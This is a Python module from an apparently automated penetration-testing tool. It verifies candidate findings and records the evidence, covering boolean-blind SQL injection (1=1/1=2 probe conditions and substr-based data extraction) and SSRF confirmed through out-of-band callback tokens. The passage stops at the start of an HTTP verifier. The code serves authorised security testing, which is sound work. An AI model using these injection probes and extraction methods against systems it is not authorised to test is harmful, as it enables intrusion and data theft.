"""类别化验证 oracle（docs/266）——独立验证，不把状态码差异直接当影响。

工具返回结构化 verdict/evidence；验证成功（reproduced）时经统一桥
（proof_gate.promote_finding_from_verification）附带 exchange 证据引用、走 proof gate、
store.verify_finding + ProofObject 升级 linked finding；不满足则记录 proof gap。
（docs/359 P0-2：验证成功不能停留在 candidate。）
"""

from __future__ import annotations

import contextlib
import hashlib
import json
import re
import statistics
from typing import Any
from urllib.parse import quote

from pydantic import BaseModel, Field

from qsight.core.capability_tools import _http_full, _http_one


def _jsonish(s: str) -> Any:
    with contextlib.suppress(Exception):
        return json.loads(s)
    return None


def _headers_text(headers: Any) -> str:
    if isinstance(headers, dict):
        return "\n".join(f"{k}: {v}" for k, v in headers.items())[:8000]
    return str(headers or "")[:8000]


def _exchange_payload(*, method: str, url: str, status: int,
                      req_body: str = "", resp_body: str = "",
                      req_headers: Any = None, resp_headers: Any = None) -> dict[str, Any]:
    return {"method": str(method or "GET").upper(), "url": str(url or ""),
            "status": int(status or 0), "req_body": str(req_body or "")[:4000],
            "resp_body": str(resp_body or "")[:8000],
            "req_headers": _headers_text(req_headers),
            "resp_headers": _headers_text(resp_headers)}


async def _record_exchange(ctx: Any, payload: dict[str, Any]) -> int:
    """Persist one verification request/response as an exchange evidence ref."""
    try:
        eid = int(await ctx.store.add_exchange(
            task_id=ctx.task_id, intent_id=int(getattr(ctx, "intent_id", 0) or 0),
            method=payload.get("method") or "GET", url=payload.get("url") or "",
            status=int(payload.get("status") or 0),
            req_body=str(payload.get("req_body") or ""),
            resp_body=str(payload.get("resp_body") or ""),
            req_headers=str(payload.get("req_headers") or ""),
            resp_headers=str(payload.get("resp_headers") or "")))
        with contextlib.suppress(Exception):
            from qsight.core import evidence_integrity as _ei_v
            await _ei_v.link_exchange(
                ctx.store, ctx.task_id,
                str((getattr(ctx, "extra", {}) or {}).get("_tool_call_id") or ""),
                eid, intent_id=int(getattr(ctx, "intent_id", 0) or 0))
        return eid
    except Exception:                                          # noqa: BLE001
        return 0


async def _resolve_linked_finding_general(
    ctx: Any, *, urls: list[str] | tuple[str, ...] = (),
    tokens: list[str] | tuple[str, ...] = (),
) -> tuple[int, list[int]]:
    """Find the candidate finding a successful verify_* result belongs to.

    Matching is deliberately conservative: endpoint path (or full URL)/keyword
    hints must appear in the finding's title/evidence/report/target/endpoint.
    Multiple different-root-cause matches are not guessed; callers must pass
    ``finding_id`` explicitly.
    """
    from urllib.parse import urlsplit

    from qsight.db.rows import _finding_identity, _finding_identity_match

    norm_urls: list[str] = []
    paths: list[str] = []
    for raw in urls or []:
        value = str(raw or "").strip()
        if not value:
            continue
        norm_urls.append(value.lower())
        try:
            path = (urlsplit(value).path or "").strip().lower()
        except Exception:                                      # noqa: BLE001
            path = ""
        path = path.rstrip("/") or "/"
        if len(path) >= 2 and path != "/" and path not in paths:
            paths.append(path)
    # Boundary lookahead: "/login" must not match "/phpmyadmin/login.php" or
    # "/login.php".  The real task linked a /login verification to the
    # phpMyAdmin finding solely because "/login" is a substring of
    # "/phpmyadmin/login.php".
    _url_marks = [re.compile(re.escape(u) + r"(?=$|[?#\s'\"<),;:])", re.I)
                  for u in norm_urls]
    _path_marks = [re.compile(re.escape(p) + r"(?=$|[?#\s'\"<),;:])", re.I)
                   for p in paths]
    toks = [str(t or "").strip().lower() for t in (tokens or [])
            if len(str(t or "").strip()) >= 4]
    rows = await ctx.store._fetchall(
        "SELECT id, intent_id, title, evidence, COALESCE(report,'') report, verify_state,"
        " COALESCE(vulnclass,'') vulnclass, COALESCE(root_cause,'') root_cause,"
        " COALESCE(parameter,'') parameter, COALESCE(endpoint,'') endpoint,"
        " COALESCE(target,'') target, COALESCE(affected_endpoints,'[]') affected_endpoints"
        " FROM findings WHERE task_id=? AND COALESCE(status,'')<>'merged'"
        " AND COALESCE(verify_state,'') NOT IN ('verified','discarded','not_reproduced')"
        " ORDER BY id DESC LIMIT 200", (ctx.task_id,))
    cands: list[int] = []
    rows_by_id: dict[int, Any] = {}
    for r in rows or []:
        blob = "\n".join(str(r[k] or "") for k in (
            "title", "evidence", "report", "target", "endpoint",
            "affected_endpoints")).lower()
        hit = any(rx.search(blob) for rx in _url_marks)
        if not hit:
            hit = any(rx.search(blob) for rx in _path_marks)
        if not hit:
            hit = any(t in blob for t in toks)
        if not hit:
            continue
        cid = int(r["id"])
        cands.append(cid)
        rows_by_id[cid] = r
    my_intent = int(getattr(ctx, "intent_id", 0) or 0)
    cands.sort(key=lambda cid: int(rows_by_id[cid]["intent_id"] or 0) == my_intent)
    if len(cands) == 1:
        return cands[0], cands
    if len(cands) > 1:
        idents = {
            cid: _finding_identity(
                str(rows_by_id[cid]["title"] or ""), str(rows_by_id[cid]["evidence"] or ""),
                target=str(rows_by_id[cid]["target"] or ""),
                endpoint=str(rows_by_id[cid]["endpoint"] or ""),
                parameter=str(rows_by_id[cid]["parameter"] or ""),
                vulnclass=str(rows_by_id[cid]["vulnclass"] or ""),
                root_cause=str(rows_by_id[cid]["root_cause"] or ""))
            for cid in cands}
        first = idents[cands[0]]
        if all(_finding_identity_match(first, idents[cid]) for cid in cands[1:]):
            return cands[0], cands
    return 0, cands


async def _bridge_verify_success(
    ctx: Any, finding_id: int, *, source: str, url: str = "",
    hint_urls: list[str] | None = None,
    exchange_payloads: list[dict[str, Any]] | None = None,
    success_detail: str = "", positive: str = "", negative: str = "",
    oracle: str = "", evidence_quotes: str = "", proof_level: int = 3,
    proof_basis: str = "executed-live", note: str = "",
    minimal_request: str = "", scope_asset: str = "",
    retests: list[str] | None = None, extra: dict[str, Any] | None = None,
    auto_match: bool = True, tokens: list[str] | None = None,
) -> dict[str, Any]:
    """Common writeback for every category verifier (docs/359 P0-2).

    Records the verify requests as exchanges, resolves the linked finding when
    the caller did not pass one, then delegates the proof gate + ProofObject +
    disposition reopen to ``promote_finding_from_verification``.
    """
    from qsight.core.proof_gate import promote_finding_from_verification

    payloads = [p for p in (exchange_payloads or []) if isinstance(p, dict)]
    exchange_ids: list[int] = []
    for payload in payloads:
        eid = await _record_exchange(ctx, payload)
        if eid:
            exchange_ids.append(eid)
    extra_payload = dict(extra or {})
    if isinstance(extra_payload.get("chain_steps"), list):
        extra_payload["chain_steps"] = _chain_steps_with_exchanges(
            extra_payload["chain_steps"], exchange_ids)
    fid = int(finding_id or 0)
    candidates: list[int] = []
    if not fid and auto_match:
        match_urls = list(hint_urls or ([] if not url else [url]))
        fid, candidates = await _resolve_linked_finding_general(
            ctx, urls=match_urls, tokens=list(tokens or []))
    detail = success_detail or note
    if not fid and auto_match:
        detail = (f"{source} 验证成功（{success_detail[:200]}），但没有 linked finding"
                  f"（未传 finding_id，按证据匹配到 {candidates if candidates else '0 条候选'}）；"
                  "请先 report_finding 或显式传 finding_id。")
    wb = await promote_finding_from_verification(
        ctx.store, ctx.task_id, fid, source=source,
        intent_id=int(getattr(ctx, "intent_id", 0) or 0),
        worker=str(getattr(ctx, "worker", "") or source),
        note=note or f"{source} 独立复现：{success_detail[:300]}",
        success_detail=success_detail, positive=positive, negative=negative,
        oracle=oracle, evidence_quotes=evidence_quotes, proof_level=proof_level,
        proof_basis=proof_basis, exchange_ids=exchange_ids,
        minimal_request=minimal_request, scope_asset=scope_asset or url,
        retests=list(retests or []), extra=extra_payload)
    if candidates and not wb.get("candidate_ids"):
        wb["candidate_ids"] = candidates
    return wb


def _chain_steps_with_exchanges(steps: Any, exchange_ids: list[int]) -> list[Any]:
    """Attach recorded exchange refs to structured chain steps (by order).

    Each step remains a serialisable dict inside ProofObject.extra; when the
    step already carries ``exchange_ref`` it is preserved.  This makes a chain
    proof auditable: every step points at the exact request/response evidence.
    """
    out: list[Any] = []
    for i, step in enumerate(steps or []):
        if not isinstance(step, dict):
            out.append(step)
            continue
        s = dict(step)
        if i < len(exchange_ids) and not s.get("exchange_ref"):
            s["exchange_ref"] = f"exchange:{exchange_ids[i]}"
        out.append(s)
    return out


async def _append_chain_proof_for_verified(
    ctx: Any, wb: dict[str, Any], finding_id: int, *,
    chain_steps: list[dict[str, Any]], target: str, credential_id: int,
    positive: str, negative: str, oracle: str, quotes: list[str],
    source: str = "verify_session", verifier: str = "verify_session:chain",
    retest: str = "", method: str = "GET", status: int = 0, length: int = 0,
) -> dict[str, Any]:
    """Append a chain-step ProofObject to an already-verified finding once."""
    if not (wb.get("already_verified") and int(finding_id or 0) and chain_steps):
        return wb
    from qsight.core import proof_object as _po

    existing: list[Any] = []
    with contextlib.suppress(Exception):
        existing = await _po.get_proof_chain(ctx.store, ctx.task_id)
    if any(int(getattr(p, "finding_id", 0) or 0) == int(finding_id)
           and bool((getattr(p, "extra", {}) or {}).get("chain_steps"))
           for p in (existing or [])):
        wb["chain_proof_skipped"] = "already_has_chain_steps"
        return wb
    ex_ids: list[int] = []
    for x in wb.get("exchange_refs") or []:
        with contextlib.suppress(Exception):
            s = str(x or "")
            if s.startswith("exchange:"):
                ex_ids.append(int(s.split(":", 1)[1]))
    chain = _chain_steps_with_exchanges(chain_steps, ex_ids)
    frow = await ctx.store._fetchone(
        "SELECT title FROM findings WHERE task_id=? AND id=?",
        (ctx.task_id, int(finding_id)))
    claim = str((frow["title"] if frow is not None else "") or f"finding #{int(finding_id)}")
    proof = _po.build_proof_object(
        claim=claim[:300], scope_asset=str(target)[:512],
        minimal_request=f"{method.upper()} {target} with credential #{credential_id}",
        positive_control=str(positive or "")[:1000],
        negative_control=str(negative or "")[:1000],
        oracle=str(oracle or "")[:2000], proof_level=3, proof_basis="executed-live",
        evidence_refs=[f"finding:{int(finding_id)}"] + [f"exchange:{x}" for x in ex_ids],
        quotes=list(quotes or []), retests=[retest or f"{source}: chain verification"],
        verifier=verifier,
        created_by=str(getattr(ctx, "worker", "") or source),
        task_id=str(ctx.task_id), finding_id=int(finding_id),
        extra={"source": source, "credential_id": int(credential_id),
               "chain_steps": chain, "chain_backfill": True})
    stored = await _po.store_proof(
        ctx.store, ctx.task_id, proof, require_verified=True,
        actor=str(getattr(ctx, "worker", "") or source),
        intent_id=int(getattr(ctx, "intent_id", 0) or 0))
    wb["chain_proof_id"] = str(getattr(stored, "proof_id", "") or "")
    wb["chain_proof_digest"] = str(getattr(stored, "certificate_digest", "") or "")
    wb["chain_steps"] = chain
    return wb


def _sqli_probe_request(url: str, body_template: str, cond: str, *, encoded: bool = False) -> tuple[str, str]:
    """把 {{cond}} 替换成具体 SQL 条件，返回 (url, body)。"""
    if encoded:
        cond_url = quote(cond, safe="")
        return (url.replace("{{cond}}", cond_url) if "{{cond}}" in url else url,
                body_template.replace("{{cond}}", cond) if "{{cond}}" in body_template else body_template)
    return (url.replace("{{cond}}", cond) if "{{cond}}" in url else url,
            body_template.replace("{{cond}}", cond) if "{{cond}}" in body_template else body_template)


async def _resolve_linked_finding(ctx: Any, url: str, mode: str) -> tuple[int, list[int]]:
    """verify_sqli 没显式给 finding_id 时，按 URL 路径 + SQLi 语义找唯一 linked finding。"""
    from urllib.parse import urlsplit

    base = str(url or "").replace("{{cond}}", "1").split("?", 1)[0]
    try:
        path = (urlsplit(base).path or "").strip().lower()
    except Exception:
        path = ""
    if not path or path == "/":
        return 0, []
    rows = await ctx.store._fetchall(
        "SELECT id, intent_id, title, evidence, COALESCE(report,'') report, verify_state,"
        " COALESCE(vulnclass,'') vulnclass, COALESCE(root_cause,'') root_cause,"
        " COALESCE(parameter,'') parameter, COALESCE(endpoint,'') endpoint,"
        " COALESCE(target,'') target"
        " FROM findings WHERE task_id=? AND COALESCE(status,'')<>'merged'"
        " AND COALESCE(verify_state,'') NOT IN ('verified','discarded','not_reproduced')"
        " ORDER BY id DESC LIMIT 200", (ctx.task_id,))
    cands: list[int] = []
    _cand_rows: dict[int, Any] = {}
    for r in rows or []:
        blob = f"{r['title'] or ''}\n{r['evidence'] or ''}\n{r['report'] or ''}".lower()
        if path not in blob:
            continue
        if not any(k in blob for k in ("sql", "注入", "injection", "sqli")):
            continue
        cands.append(int(r["id"]))
        _cand_rows[int(r["id"])] = r
    _my_intent = int(getattr(ctx, "intent_id", 0) or 0)
    # 优先选择另一条意图产出的 candidate（verify_finding 的独立性约束）。
    cands.sort(key=lambda cid: int(_cand_rows[cid]["intent_id"] or 0) == _my_intent)
    if len(cands) == 1:
        return cands[0], cands
    if len(cands) > 1:
        # 老库里遗留的同根因重复（#10/#12）未合并时：只有确认它们同根因才
        # 选一个 canonical 继续；否则不猜，写 gap 让人工/显式 finding_id 指定。
        from qsight.db.rows import _finding_identity, _finding_identity_match

        idents = {
            cid: _finding_identity(
                str(_cand_rows[cid]["title"] or ""), str(_cand_rows[cid]["evidence"] or ""),
                target=str(_cand_rows[cid]["target"] or ""),
                endpoint=str(_cand_rows[cid]["endpoint"] or ""),
                parameter=str(_cand_rows[cid]["parameter"] or ""),
                vulnclass=str(_cand_rows[cid]["vulnclass"] or ""),
                root_cause=str(_cand_rows[cid]["root_cause"] or ""))
            for cid in cands}
        first = idents[cands[0]]
        if all(_finding_identity_match(first, idents[cid]) for cid in cands[1:]):
            return cands[0], cands
    return 0, cands


async def _promote_sqli_finding(
    ctx: Any, finding_id: int, *, url: str, method: str, body_template: str,
    target_expr: str, mode: str, out: str, requests: int, reps: int,
    t_true: dict[str, Any], t_false: dict[str, Any],
) -> dict[str, Any] | None:
    """verify_sqli 复现成功后的回写：proof gate 通过则升级 verified，否则写 gap。

    docs/359 P0-2：提取到数据（有正/负对照 + oracle + 证据引用）就必须把 linked
    finding 推到 verified，不允许「验证成功但 finding 仍 candidate」。
    """
    from qsight.core.proof_gate import record_proof_gap, proof_sufficient

    fid = int(finding_id or 0)
    cands: list[int] = []
    if not fid:
        fid, cands = await _resolve_linked_finding(ctx, url, mode)
        if not fid:
            await record_proof_gap(
                ctx.store, ctx.task_id, 0, source="verify_sqli",
                detail=(f"verify_sqli({mode}) 复现并提取到 {out[:120]!r}，但没有 linked "
                        "finding（未传 finding_id，按 URL 路径匹配到 "
                        f"{cands if cands else '0 条候选'}）；先 report_finding 或显式传 finding_id。"),
                intent_id=int(getattr(ctx, "intent_id", 0) or 0))
            return {"finding_id": 0, "verify_state": "", "gate": "gap",
                    "promoted": False, "gap": "no_linked_finding",
                    "candidate_ids": cands}
    row = await ctx.store._fetchone(
        "SELECT * FROM findings WHERE task_id=? AND id=?", (ctx.task_id, fid))
    if not row:
        await record_proof_gap(
            ctx.store, ctx.task_id, fid, source="verify_sqli",
            detail=f"verify_sqli 复现成功（extracted={out[:120]!r}），但 finding #{fid} "
                   "不存在/不属于本任务。")
        return {"finding_id": fid, "verify_state": "", "gate": "gap",
                "promoted": False, "gap": "finding_not_found"}
    finding = dict(row)
    if int(finding.get("intent_id") or 0) == int(getattr(ctx, "intent_id", 0) or 0):
        await record_proof_gap(
            ctx.store, ctx.task_id, fid, source="verify_sqli",
            detail=f"verify_sqli 复现成功（extracted={out[:120]!r}），但复核意图与原始发现意图相同；"
                   "独立复核必须来自另一条意图。")
        return {"finding_id": fid, "verify_state": str(finding.get("verify_state") or ""),
                "gate": "gap", "promoted": False, "gap": "same_intent"}
    if (str(finding.get("verify_state") or "") == "verified"
            and proof_sufficient(finding.get("proof_level"), finding.get("evidence_quotes"))):
        if str(finding.get("disposition") or "").strip().lower() == "fixed":
            with contextlib.suppress(Exception):
                await ctx.store.set_finding_disposition(
                    ctx.task_id, fid, "open",
                    intent_id=int(getattr(ctx, "intent_id", 0) or 0),
                    note="verify_sqli 再次复现成功 → disposition 重新打开")
        return {"finding_id": fid, "verify_state": "verified", "gate": "verified",
                "promoted": False, "already_verified": True}

    u_true, b_true = _sqli_probe_request(url, body_template, "1=1", encoded=True)
    u_false, b_false = _sqli_probe_request(url, body_template, "1=2", encoded=True)
    sig_t = t_true.get("sig")
    sig_f = t_false.get("sig")
    sha_t = str(sig_t[2] if isinstance(sig_t, (tuple, list)) and len(sig_t) >= 3 else "")
    sha_f = str(sig_f[2] if isinstance(sig_f, (tuple, list)) and len(sig_f) >= 3 else "")
    body_t = str(t_true.get("body") or "")
    body_f = str(t_false.get("body") or "")
    status_t = int(t_true.get("status") or 0)
    status_f = int(t_false.get("status") or 0)
    len_t = int(t_true.get("len") or len(body_t))
    len_f = int(t_false.get("len") or len(body_f))
    ex_t = ex_f = 0
    try:
        if hasattr(ctx.store, "add_exchange"):
            ex_t = int(await ctx.store.add_exchange(
                task_id=ctx.task_id, method=method, url=u_true, status=status_t,
                req_body=b_true[:4000], resp_body=body_t[:8000],
                intent_id=int(getattr(ctx, "intent_id", 0) or 0)))
            ex_f = int(await ctx.store.add_exchange(
                task_id=ctx.task_id, method=method, url=u_false, status=status_f,
                req_body=b_false[:4000], resp_body=body_f[:8000],
                intent_id=int(getattr(ctx, "intent_id", 0) or 0)))
    except Exception:
        pass
    exchange_refs = [f"exchange:{x}" for x in (ex_t, ex_f) if x]
    if ex_t or ex_f:
        try:
            _raw_refs = finding.get("traffic_refs")
            if isinstance(_raw_refs, str):
                _raw_refs = json.loads(_raw_refs or "[]")
            _refs: list[int] = []
            for _v in _raw_refs if isinstance(_raw_refs, (list, tuple)) else []:
                with contextlib.suppress(TypeError, ValueError):
                    _eid = int(_v)
                    if _eid > 0 and _eid not in _refs:
                        _refs.append(_eid)
            for _eid in (ex_t, ex_f):
                if _eid and int(_eid) not in _refs:
                    _refs.append(int(_eid))
            await ctx.store._exec(
                "UPDATE findings SET traffic_refs=?, updated_at=strftime('%Y-%m-%dT%H:%M:%S+00:00','now')"
                " WHERE task_id=? AND id=?",
                (json.dumps(_refs[:60]), ctx.task_id, fid))
            finding["traffic_refs"] = json.dumps(_refs[:60])
        except Exception:
            pass
    extract_line = (f"verify_sqli({mode}) target_expr={target_expr[:160]} "
                    f"extracted={out[:240]} requests={requests}")
    baseline_t = (f"true_baseline(1=1): HTTP {status_t} len={len_t} sha1={sha_t[:16]} "
                  f"body={body_t[:160]!r}")
    baseline_f = (f"false_baseline(1=2): HTTP {status_f} len={len_f} sha1={sha_f[:16]} "
                  f"body={body_f[:160]!r}")
    record = ("\n\n[verify_sqli 独立复现｜proof_level=3]\n" + extract_line
              + "\n" + baseline_t + "\n" + baseline_f
              + ("\n" + " ".join(exchange_refs) if exchange_refs else ""))
    old_ev = str(finding.get("evidence") or "")
    if extract_line not in old_ev:
        new_ev = (old_ev + record)[:80000]
        await ctx.store._exec(
            "UPDATE findings SET evidence=?, updated_at=strftime('%Y-%m-%dT%H:%M:%S+00:00','now') WHERE task_id=? AND id=?",
            (new_ev, ctx.task_id, fid))
        finding["evidence"] = new_ev
    # 可审计的验证记录（即使 finding 回写随后被 critic 拒绝，证据仍在）
    act_body = "\n".join((f"finding #{fid} gate=verified", extract_line,
                          baseline_t, baseline_f,
                          " ".join(exchange_refs)))[:1800]
    act_id = 0
    try:
        seq = await ctx.store.add_activity(
            ctx.task_id, int(getattr(ctx, "intent_id", 0) or 0), 0, "system",
            "verify_sqli 独立复现（SQL 盲注提取）", act_body, kind="system")
        arow = await ctx.store._fetchone(
            "SELECT id FROM activity WHERE task_id=? AND seq=?", (ctx.task_id, int(seq or 0)))
        act_id = int(arow["id"]) if arow else 0
    except Exception:
        act_id = 0
    quotes_parts = [extract_line]
    body_quote_t = body_t.strip()[:80]
    body_quote_f = body_f.strip()[:80]
    if len(body_quote_t) >= 4:
        quotes_parts.append(body_quote_t)
    if len(body_quote_f) >= 4 and body_quote_f != body_quote_t:
        quotes_parts.append(body_quote_f)
    evidence_quotes = "\n".join(dict.fromkeys(quotes_parts))[:4000]
    oracle_txt = (
        "SQL 布尔盲注 oracle：同一请求模板下 1=1 与 1=2 分别命中不同的响应指纹；"
        f"substr(({target_expr[:120]}),pos,1) 为真时命中 1=1 基线、为假时命中 1=2 基线，"
        f"逐字符二分提取得到 {out[:80]!r}；这是数据库条件控制的差异，不是状态码差异。")
    note = (
        f"verify_sqli({mode}) 独立复现：{extract_line[:220]}\n"
        f"正对照：1=1 命中 true 基线（HTTP {status_t}, len={len_t}, sha1={sha_t[:16]}）\n"
        f"负对照：1=2 命中 false 基线（HTTP {status_f}, len={len_f}, sha1={sha_f[:16]}）\n"
        f"oracle：{oracle_txt[:420]}"
    )[:1000]
    try:
        result = await ctx.store.verify_finding(
            ctx.task_id, fid, intent_id=int(getattr(ctx, "intent_id", 0) or 0),
            result="verified", note=note, proof_level=3,
            proof_basis="executed-live", evidence_quotes=evidence_quotes,
            counterevidence="")
    except Exception as exc:                                   # noqa: BLE001
        await record_proof_gap(
            ctx.store, ctx.task_id, fid, source="verify_sqli",
            detail=f"verify_sqli 复现成功，但 verify_finding 写回失败：{type(exc).__name__}: {exc}")
        return {"finding_id": fid, "verify_state": "", "gate": "gap",
                "promoted": False, "gap": "verify_error", "error": str(exc)[:200]}
    state = str(result.get("verify_state") or "suspect")
    if state != "verified":
        _issues = ", ".join(str(x) for x in (result.get("critique") or {}).get("issue_codes", [])[:6])
        await record_proof_gap(
            ctx.store, ctx.task_id, fid, source="verify_sqli",
            detail=f"verify_sqli({mode}) 已提取 {out[:120]}，但 store proof gate/critic "
                   f"未放行为 verified（state={state}"
                   + (f", issues={_issues}" if _issues else "") + "）。")
        return {"finding_id": fid, "verify_state": state, "gate": "gap",
                "promoted": False, "gap": "proof_gate", "critique": result.get("critique") or {}}
    if str(finding.get("disposition") or "").strip().lower() == "fixed":
        # 独立复现成功说明漏洞仍在 → 重新打开 disposition（不覆盖 verify_state）。
        with contextlib.suppress(Exception):
            await ctx.store.set_finding_disposition(
                ctx.task_id, fid, "open", intent_id=int(getattr(ctx, "intent_id", 0) or 0),
                note="verify_sqli 再次复现成功 → disposition 重新打开")
    proof_id = ""
    proof_error = ""
    try:
        from qsight.core import proof_object as _po

        claim = str(finding.get("title") or f"finding #{fid}")
        scope = url or (str(finding.get("evidence") or "").split(" ")[0] or f"finding:{fid}")
        refs = [f"finding:{fid}"]
        if act_id:
            refs.append(f"activity:{act_id}")
        refs.extend(exchange_refs)
        proof = _po.build_proof_object(
            claim=claim[:300], scope_asset=scope[:512],
            minimal_request=f"{str(method).upper()} {u_true} body={b_true[:400]}"[:4000],
            positive_control=f"1=1 → {baseline_t}"[:1000],
            negative_control=f"1=2 → {baseline_f}"[:1000],
            oracle=oracle_txt[:2000],
            proof_level=3, proof_basis="executed-live",
            evidence_refs=refs[:12], quotes=quotes_parts,
            retests=[f"verify_sqli {mode}: requests={requests}, repeats={reps}, "
                     "true/false 基线指纹不同"],
            verifier=f"verify_sqli:intent:{int(getattr(ctx, 'intent_id', 0) or 0)}",
            created_by=str(getattr(ctx, "worker", "") or "verify_sqli"),
            task_id=str(ctx.task_id or ""), finding_id=int(fid),
            extra={"intent_id": int(getattr(ctx, "intent_id", 0) or 0),
                   "source": "verify_sqli", "mode": mode,
                   "target_expr": target_expr[:300], "extracted": out[:500]},
        )
        stored = await _po.store_proof(
            ctx.store, ctx.task_id, proof, require_verified=True,
            actor=str(getattr(ctx, "worker", "") or "verify_sqli"),
            intent_id=int(getattr(ctx, "intent_id", 0) or 0))
        proof_id = str(stored.proof_id or "")
        if proof_id:
            suffix = f"\nproof_id={proof_id} proof_digest={stored.certificate_digest}"
            nrow = await ctx.store._fetchone(
                "SELECT COALESCE(verify_note,'') verify_note FROM findings"
                " WHERE task_id=? AND id=?", (ctx.task_id, fid))
            old_note = str(nrow["verify_note"] or "") if nrow else ""
            await ctx.store._exec(
                "UPDATE findings SET verify_note=? WHERE task_id=? AND id=?",
                ((old_note[:max(0, 1000 - len(suffix))] + suffix)[:1000], ctx.task_id, fid))
    except Exception as exc:                                   # noqa: BLE001
        proof_error = f"{type(exc).__name__}: {str(exc)[:180]}"
        await record_proof_gap(
            ctx.store, ctx.task_id, fid, source="verify_sqli.proof_object",
            detail=f"finding 已升级 verified，但 ProofObject 生成失败：{proof_error}")
    return {"finding_id": fid, "verify_state": "verified", "gate": "verified",
            "promoted": True, "proof_id": proof_id,
            "proof_error": proof_error,
            "evidence_refs": refs if 'refs' in locals() else exchange_refs,
            "extracted_chars": len(out)}


class VerifySSRFArgs(BaseModel):
    token: str = Field(description="oast_new 返回的回连令牌")
    min_hits: int = Field(default=1, description="判定复现所需最少命中数")
    finding_id: int = Field(default=0, description="可选：验证通过时回写该 finding（需另一条意图独立复核）")


async def verify_ssrf(ctx: Any, token: str = "", min_hits: int = 1,
                      finding_id: int = 0) -> str:
    from qsight.core.oast_providers.base import OastProviderError
    from qsight.core.oast_service import get_oast_service

    try:
        _res = await get_oast_service().check(token, settings=getattr(ctx, "settings", None))
    except OastProviderError as exc:
        _detail = exc.message + (("；" + exc.hint) if exc.hint else "")
        return json.dumps({"kind": "ssrf/oast", "verdict": "unknown",
                           "token": token, "hits": 0, "sample": [], "writeback": None,
                           "exchange_refs": [], "error": _detail[:300],
                           "note": f"查询回连失败（{_detail[:240]}）；这不代表没有回连，"
                                   "确认 OAST 通道/令牌后重试，或改用带内 oracle"},
                          ensure_ascii=False)[:6000]
    except Exception as exc:  # noqa: BLE001 - 验证器返回 unknown 而不是打断图
        _detail = f"查询回连异常（{type(exc).__name__}）"
        return json.dumps({"kind": "ssrf/oast", "verdict": "unknown",
                           "token": token, "hits": 0, "sample": [], "writeback": None,
                           "exchange_refs": [], "error": _detail,
                           "note": "查询回连异常；这不代表没有回连，确认 OAST 通道/令牌后重试，"
                                   "或改用带内 oracle"},
                          ensure_ascii=False)[:6000]
    hits = [h for h in (getattr(_res, "hits", None) or []) if isinstance(h, dict)]
    _complete = bool(getattr(_res, "complete", True))
    _warning = str(getattr(_res, "warning", "") or "")
    need = max(1, int(min_hits or 1))
    ok = len(hits) >= need
    if not ok:
        _note = ("没有观察到回连：确认目标可达性/回连地址/协议，或改用带内 oracle"
                 if _complete else
                 f"回连查询未完成（{_warning or '通道异常'}）；这不代表没有回连，"
                 "确认 OAST 通道/令牌后重试，或改用带内 oracle")
        return json.dumps({"kind": "ssrf/oast", "verdict": "unknown",
                           "token": token, "hits": len(hits), "sample": hits[:5],
                           "writeback": None, "exchange_refs": [],
                           "complete": _complete, "note": _note},
                          ensure_ascii=False)[:6000]
    # docs/359 P0-2：回连成功也必须落到 exchange 证据 + finding 升级桥。
    sample_hits = [h for h in hits[:8] if isinstance(h, dict)]
    payloads: list[dict[str, Any]] = []
    quotes: list[str] = []
    for h in sample_hits:
        method = str(h.get("method") or "GET").upper()
        path = str(h.get("path") or "")
        ua = str(h.get("ua") or "")
        body = str(h.get("body") or "")
        record = (f"OAST hit token={token} method={method} path={path}"
                  f" ua={ua} body={body}")[:2000]
        payloads.append(_exchange_payload(
            method=method, url=(path or f"oast://{token}"), status=0,
            req_body=body, resp_body=record))
        if len(path.strip()) >= 4:
            quotes.append(path.strip()[:200])
        if len(body.strip()) >= 4:
            quotes.append(body.strip()[:200])
    if not quotes:
        quotes.append(f"OAST hit token={token}")
    quotes = list(dict.fromkeys(quotes))[:6]
    detail = (f"verify_ssrf 收到 {len(hits)} 次回连（阈值 {need}）："
              + "; ".join(f"{h.get('method') or 'GET'} {h.get('path') or ''}"
                          + (f" body={str(h.get('body') or '')[:80]!r}"
                             if h.get("body") else "")
                          for h in sample_hits[:3]))[:300]
    positive = (f"OAST 令牌 {token} 命中 {len(hits)} 次（阈值 {need}）；样本："
                + "; ".join(f"{h.get('method') or 'GET'} {str(h.get('path') or '')[:120]}"
                            for h in sample_hits[:3]))[:600]
    negative = (f"同一令牌无回连（命中<{need}）时 verdict=unknown 且不写回；"
                f"令牌为一次性随机值，仅出现在注入载荷中，普通扫描/背景流量不会携带。")
    oracle = ("带外回连 oracle：随机 OAST 令牌仅由漏洞载荷发出，目标服务端主动请求该"
              "回调地址才会产生 hit；不是状态码或关键词差异。")
    wb = await _bridge_verify_success(
        ctx, finding_id, source="verify_ssrf", url="",
        exchange_payloads=payloads, success_detail=detail,
        positive=positive, negative=negative, oracle=oracle,
        evidence_quotes="\n".join(quotes), proof_level=3,
        note=f"verify_ssrf 独立复现：{detail[:300]}",
        minimal_request=f"OAST callback token={token}; hits={len(hits)}",
        scope_asset=f"oast:{token}", retests=[f"verify_ssrf: hits={len(hits)}"],
        extra={"token": token, "hits": len(hits), "min_hits": need},
        tokens=[token])
    return json.dumps({"kind": "ssrf/oast", "verdict": "reproduced",
                       "token": token, "hits": len(hits), "sample": hits[:5],
                       "writeback": wb,
                       "exchange_refs": wb.get("exchange_refs") or [],
                       "note": "有回连=可复现；已附 exchange 证据并通过 proof gate 尝试升级 "
                               "linked finding（writeback.gate 为 verified/gap）"},
                      ensure_ascii=False)[:8000]


class VerifyHTTPArgs(BaseModel):
    url: str = Field(description="验证请求 URL（授权范围内）")
    method: str = Field(default="GET", description="HTTP 方法")
    headers: dict[str, str] = Field(default_factory=dict, description="请求头/会话")
    body: str = Field(default="", description="原始 body（可选）")
    json_body: str = Field(default="", description="JSON body 字符串（可选，优先）")
    expect_status: int = Field(default=0, description="期望状态码；0=不校验")
    expect_contains: str = Field(default="", description="响应应包含的文本")
    expect_not_contains: str = Field(default="", description="响应不应包含的文本")
    expect_json: str = Field(default="", description="期望 JSON 键值（JSON 字符串/dict 子集）")
    repeat: int = Field(default=1, description="重复次数（1..5）")
    timeout_s: float = Field(default=25.0, description="超时秒")
    finding_id: int = Field(default=0, description="可选：验证通过时回写该 finding（需另一条意图独立复核）")
    control_url: str = Field(default="", description="可选：负对照 URL（如不存在命令/无效身份），不能命中 expect_contains")


async def verify_http(ctx: Any, url: str = "", method: str = "GET",
                      headers: dict[str, str] | None = None, body: str = "",
                      json_body: str = "", expect_status: int = 0, expect_contains: str = "",
                      expect_not_contains: str = "", expect_json: str = "",
                      repeat: int = 1, timeout_s: float = 25.0,
                      finding_id: int = 0, control_url: str = "") -> str:
    jb = _jsonish(json_body) if json_body else None
